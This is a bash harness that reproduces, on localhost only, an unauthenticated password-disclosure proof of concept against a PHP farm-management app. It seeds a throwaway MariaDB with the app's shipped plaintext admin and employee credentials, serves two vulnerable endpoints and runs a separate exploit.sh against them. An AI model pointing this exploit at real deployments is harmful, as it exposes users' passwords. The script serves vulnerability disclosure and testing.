#!/usr/bin/env bash
# Local reproduction harness for the unauthenticated password-disclosure PoC.
# Stands up a throwaway MariaDB + PHP server, seeds the shipped admin rows,
# and runs exploit.sh against it. Nothing touches your system MySQL.
#
# Usage:
#   APP=/path/to/Farm-Management-System-IOT-master ./reproduce_local.sh
#
# Requirements: mariadb-install-db, mariadbd (or mysqld), php, curl.
set -euo pipefail

APP="${APP:?Set APP=/path/to/Farm-Management-System-IOT-master}"
WORK="$(mktemp -d)"
DB="$WORK/data"
SOCK="$WORK/mysql.sock"
POC="$WORK/webroot"
PORT=8098

cleanup() {
  echo "[*] Cleaning up..."
  pkill -f "127.0.0.1:$PORT" 2>/dev/null || true
  mysqladmin --no-defaults -uroot --socket="$SOCK" shutdown 2>/dev/null || true
  sleep 1
  rm -rf "$WORK"
}
trap cleanup EXIT

echo "[*] Work dir: $WORK"

# 1) throwaway MariaDB
mkdir -p "$DB"
mariadb-install-db --no-defaults --datadir="$DB" \
  --auth-root-authentication-method=normal >/dev/null 2>&1
/usr/sbin/mariadbd --no-defaults --datadir="$DB" --socket="$SOCK" \
  --skip-networking --pid-file="$WORK/m.pid" >"$WORK/mariadbd.log" 2>&1 &
for i in $(seq 1 30); do
  mysql --no-defaults -uroot --socket="$SOCK" -e 'SELECT 1' >/dev/null 2>&1 && break
  sleep 1
done
echo "[*] MariaDB up"

# 2) seed the credentials shipped in fmsmy.sql
mysql --no-defaults -uroot --socket="$SOCK" <<'SQL'
CREATE DATABASE IF NOT EXISTS fmsmy;
USE fmsmy;
CREATE TABLE admin (
  Id varchar(100) NOT NULL PRIMARY KEY,
  User_Name varchar(50) NOT NULL,
  Password varchar(20) DEFAULT NULL
);
INSERT INTO admin VALUES ('emp1','sa','12'),('emp3','pasan','123');
CREATE TABLE farmshopemployee (
  Id char(20) NOT NULL PRIMARY KEY, First_Name char(20), Last_Name char(20),
  Tele_Number char(20), Email char(20), Address char(50), Salary char(50),
  Username char(20), Password char(15)
);
INSERT INTO farmshopemployee VALUES
  ('120','Sam','Livera','0711491219','htag9320@gmail.com','terteyetyt','25000','sam123','tgthh');
SQL
echo "[*] Seeded admin + farmshopemployee"

# 3) serve the two vulnerable endpoints.
#    Only change vs the originals: count($data) -> count((array)$data),
#    emulating PHP <=7.1 so the app runs on modern PHP. Vuln logic unchanged.
mkdir -p "$POC/module"
for f in getAdminUnPw.php GetShopUnPW.php; do
  sed 's/count(\$data)/count((array)$data)/' "$APP/module/$f" > "$POC/module/$f"
done
( cd "$POC" && php -d mysqli.default_socket="$SOCK" -S "127.0.0.1:$PORT" \
    >"$WORK/php.log" 2>&1 & )
sleep 2
echo "[*] PHP server on http://127.0.0.1:$PORT"
echo

# 4) exploit
HERE="$(cd "$(dirname "$0")" && pwd)"
bash "$HERE/exploit.sh" "http://127.0.0.1:$PORT" sa
echo
echo "[*] Also try: $HERE/exploit.sh http://127.0.0.1:$PORT pasan"
